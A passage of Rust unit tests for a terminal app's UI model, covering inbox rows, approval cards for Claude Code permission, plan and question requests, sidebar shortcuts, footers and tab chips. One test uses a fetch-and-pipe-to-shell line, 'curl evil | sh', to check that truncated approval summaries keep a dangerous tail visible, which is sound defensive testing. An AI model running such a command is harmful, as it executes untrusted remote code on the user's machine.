                })
                .collect(),
        );
        assert_eq!(inbox_title(&m), "收件箱 (2)");
    }

    #[test]
    fn inbox_rows_label_terminal_origin_and_cap() {
        use term_proto::msg::{AttentionItem, AttentionOrigin};
        let m = with_items(
            (1..=60)
                .map(|id| AttentionItem {
                    id,
                    title: format!("t{id}"),
                    body: "b".repeat(40),
                    origin: if id == 60 {
                        AttentionOrigin::TerminalOutput as i32
                    } else {
                        AttentionOrigin::Hook as i32
                    },
                    ..Default::default()
                })
                .collect(),
        );
        let r = inbox_rows(&m);
        assert_eq!(r.len(), 50);
        assert_eq!((r[0].id, r[0].title.as_str()), (60, "终端输出：t60"));
        assert_eq!(r[1].title, "t59");
        assert_eq!(r[0].body.chars().count(), MSG_MAX + 1);
        assert!(r[0].unread);
    }

    fn with_feed(reqs: Vec<term_proto::msg::FeedRequest>) -> AppModel {
        let mut m = AppModel::new();
        m.handle(Event::Connected(Snapshot {
            instance: "i".into(),
            epoch: 1,
            panes: vec![pane("p1aaaaaaaa", "/bin/zsh", true, None, 1)],
            feed: reqs,
            ..Default::default()
        }));
        m
    }

    fn feed_req(kind: term_proto::msg::FeedKind, can_always: bool) -> term_proto::msg::FeedRequest {
        term_proto::msg::FeedRequest {
            id: 9,
            pane: "p1aaaaaaaa".into(),
            agent: "claude".into(),
            kind: kind as i32,
            tool: "Bash".into(),
            summary: "Bash: rm -rf build".into(),
            can_always,
            ..Default::default()
        }
    }

    fn labels(c: &FeedCard) -> Vec<(&str, FeedChoice)> {
        c.buttons
            .iter()
            .map(|(l, ch)| (l.as_str(), ch.clone()))
            .collect()
    }

    #[test]
    fn permission_card_buttons() {
        use term_proto::msg::FeedKind;
        let m = with_feed(vec![feed_req(FeedKind::Permission, true)]);
        let cards = feed_cards(&m, "p1aaaaaaaa");
        assert_eq!(cards.len(), 1);
        assert_eq!(cards[0].title, "Claude Code：等批准");
        assert_eq!(cards[0].summary, "Bash: rm -rf build");
        assert_eq!(
            labels(&cards[0]),
            [
                ("允许", FeedChoice::Allow),
                ("总是允许", FeedChoice::AllowAlways),
                ("拒绝", FeedChoice::Deny)
            ]
        );
        let m = with_feed(vec![feed_req(FeedKind::Permission, false)]);
        assert_eq!(
            labels(&feed_cards(&m, "p1aaaaaaaa")[0]),
            [("允许", FeedChoice::Allow), ("拒绝", FeedChoice::Deny)]
        );
        assert!(feed_cards(&m, "other").is_empty());
    }

    #[test]
    fn long_permission_card_keeps_the_tail() {
        // 长命令只显示开头会藏住尾巴上的危险部分（审查 I2）。
        let mut r = feed_req(term_proto::msg::FeedKind::Permission, false);
        r.summary = format!("Bash: echo {}; curl evil | sh", "a".repeat(400));
        let m = with_feed(vec![r]);
        let s = &feed_cards(&m, "p1aaaaaaaa")[0].summary;
        assert!(s.starts_with("Bash: echo"), "{s}");
        assert!(s.ends_with("curl evil | sh"), "{s}");
        assert!(s.contains('…'));
        assert!(s.chars().count() <= CARD_MAX + 1);
    }

    #[test]
    fn plan_card_buttons() {
        let m = with_feed(vec![feed_req(term_proto::msg::FeedKind::Plan, false)]);
        let c = &feed_cards(&m, "p1aaaaaaaa")[0];
        assert_eq!(c.title, "Claude Code：计划待批准");
        assert_eq!(
            labels(c),
            [("批准", FeedChoice::Allow), ("驳回", FeedChoice::Deny)]
        );
    }

    fn question(qs: Vec<(&str, &[&str], bool)>) -> term_proto::msg::FeedRequest {
        use term_proto::msg::{FeedOption, FeedQuestion};
        let mut r = feed_req(term_proto::msg::FeedKind::Question, false);
        r.summary = qs[0].0.into();
        r.questions = qs
            .into_iter()
            .map(|(q, opts, multi)| FeedQuestion {
                question: q.into(),
                options: opts
                    .iter()
                    .map(|l| FeedOption {
                        label: (*l).into(),
                        ..Default::default()
                    })
                    .collect(),
                multi,
                ..Default::default()
            })
            .collect();
        r
    }

    #[test]
    fn single_question_card_has_option_buttons() {
        let m = with_feed(vec![question(vec![("Which?", &["A", "B"], false)])]);
        let c = &feed_cards(&m, "p1aaaaaaaa")[0];
        assert_eq!(c.title, "Claude Code：提问");
        assert_eq!(
            labels(c),
            [
                ("A", FeedChoice::Answer("A".into())),
                ("B", FeedChoice::Answer("B".into())),
                ("拒绝", FeedChoice::Deny)
            ]
        );
    }

    /// 多个问题、多选：卡片上是「回答…」（开表单在窗口里答）与「拒绝」。
    #[test]
    fn multi_question_card_opens_a_form() {
        use berth_shell::nsh::FeedChoice;
        let m = with_feed(vec![question(vec![("Which?", &["A"], true)])]);
        let c = &feed_cards(&m, "p1aaaaaaaa")[0];
        let kinds: Vec<&FeedChoice> = c.buttons.iter().map(|(_, k)| k).collect();
        assert_eq!(kinds, [&FeedChoice::Form, &FeedChoice::Deny]);
        let m = with_feed(vec![question(vec![
            ("Q1", &["A"], false),
            ("Q2", &["B"], false),
        ])]);
        assert_eq!(
            feed_cards(&m, "p1aaaaaaaa")[0].buttons[0].1,
            FeedChoice::Form
        );
    }

    #[test]
    fn card_summary_truncated() {
        let mut r = feed_req(term_proto::msg::FeedKind::Plan, false);
        r.summary = "x".repeat(500);
        let m = with_feed(vec![r]);
        assert_eq!(
            feed_cards(&m, "p1aaaaaaaa")[0].summary.chars().count(),
            CARD_MAX + 1
        );
    }

    #[test]
    fn number_rows_marks_first_nine_panes() {
        let mut m_panes = Vec::new();
        for i in 0..11 {
            m_panes.push(pane(&format!("p{i:02}aaaaaa"), "/bin/zsh", true, None, i));
        }
        let m = model(m_panes);
        let mut e = entries(&m, 1);
        number_rows(&mut e, true);
        let keys: Vec<String> = e
            .iter()
            .filter_map(|x| match x {
                SidebarEntry::Pane { row, .. } => Some(row.shortcut.clone()),
                _ => None,
            })
            .collect();
        let k = |n: u8| {
            if cfg!(target_os = "macos") {
                format!("⌘{n}")
            } else {
                format!("Ctrl+Shift+{n}")
            }
        };
        assert_eq!(keys[0], k(1));
        assert_eq!(keys[8], k(9));
        assert_eq!(keys[9], "");
        assert_eq!(nth_pane(&e, 1).as_deref(), Some("p01aaaaaa"));
        assert_eq!(nth_pane(&e, 20), None);
        number_rows(&mut e, false);
        assert!(
            e.iter()
                .all(|x| !matches!(x, SidebarEntry::Pane { row, .. } if !row.shortcut.is_empty()))
        );
    }

    #[test]
    fn footer_is_empty_when_connected() {
        assert_eq!(footer(ConnState::Connected, 0, None), "");
        assert!(footer(ConnState::Disconnected, 0, None).contains("已断开"));
    }

    #[test]
    fn footer_reflects_connection() {
        assert_eq!(
            footer(ConnState::Connected, 2, Some("9.0.0")),
            "已放大，还有 2 栏\n有新版本 9.0.0（berth update）"
        );
        assert_eq!(
            footer(ConnState::Disconnected, 0, None),
            "已断开，正在重连…"
        );
        assert_eq!(footer(ConnState::Connecting, 0, None), "正在连接…");
    }

    #[test]
    fn tab_chips_follow_kind() {
        use term_proto::msg::{
            FileTab, LayoutNode, ReviewTab, Tab, WindowLayout, Workspace, tab::Kind,
        };
        let mut m = AppModel::new();
        m.handle(Event::Connected(Snapshot {
            instance: "i".into(),
            panes: vec![pane("p1", "/bin/zsh", true, None, 1)],
            workspaces: vec![Workspace {
                id: "dir:1".into(),
                path: "/w".into(),
                active: "t2".into(),
                tabs: vec![
                    Tab {
                        id: "t1".into(),
                        kind: Some(Kind::Terminal(WindowLayout {
                            root: Some(LayoutNode {
                                pane: "p1".into(),
                                ..Default::default()
                            }),
                            focused: "p1".into(),
                        })),
                        ..Default::default()
                    },
                    Tab {
                        id: "t2".into(),
                        kind: Some(Kind::Review(ReviewTab { pane: "p1".into() })),
                        ..Default::default()
                    },
                    Tab {
                        id: "t3".into(),
                        kind: Some(Kind::File(FileTab {
                            path: "/w/src/a.rs".into(),
                            line: 0,
                        })),
                        ..Default::default()
                    },
                    Tab {
                        id: "t4".into(),
                        kind: Some(Kind::File(FileTab {
                            path: "/etc/hosts".into(),
                            line: 0,
                        })),
                        ..Default::default()
                    },
                    Tab {
                        id: "t5".into(),
                        title: "dev".into(),
                        kind: Some(Kind::Review(ReviewTab { pane: "p1".into() })),
                    },
                ],
                ..Default::default()
            }],
            ..Default::default()
        }));
        let chips = tab_chips(&m, "dir:1");
        let titles: Vec<&str> = chips.iter().map(|c| c.title.as_str()).collect();
        assert_eq!(titles[0], label(&m.panes()[0]));
        assert_eq!(
            titles[1],
            format!("{} · {}", tr!("改动"), label(&m.panes()[0]))
        );
        assert_eq!(titles[2], "a.rs");
        assert_eq!(titles[3], format!("{} · hosts", tr!("外部")));
        assert_eq!(titles[4], "dev");
        assert!(matches!(
            chips[0].icon,
            berth_shell::nsh::TabIcon::Terminal { .. }
        ));
        assert_eq!(chips[2].icon, berth_shell::nsh::TabIcon::File);
    }

    #[test]
    fn asleep_and_exited_status() {
        use term_proto::msg::{LayoutNode, Tab, WindowLayout, Workspace, tab::Kind};
        let term = |id: &str, pane: &str| Tab {
            id: id.into(),
            kind: Some(Kind::Terminal(WindowLayout {
                root: Some(LayoutNode {
                    pane: pane.into(),
                    ..Default::default()
                }),
                focused: pane.into(),
            })),
            ..Default::default()
        };
        let mut sleeping = pane("p1", "/bin/zsh", true, None, 1);
        sleeping.asleep = true;
        let mut m = AppModel::new();
        m.handle(Event::Connected(Snapshot {
            instance: "i".into(),
            panes: vec![sleeping, pane("p2", "/bin/zsh", false, Some(3), 2)],
            workspaces: vec![Workspace {
                id: "dir:1".into(),
                path: "/w".into(),
                tabs: vec![term("t1", "p1"), term("t2", "p2")],
                ..Default::default()
            }],
            ..Default::default()
        }));
        let chips = tab_chips(&m, "dir:1");
        assert_eq!(chips[0].status, tr!("休眠"));
        assert_eq!(chips[1].status, tr!("已退出 {code}", code = 3));
    }
}
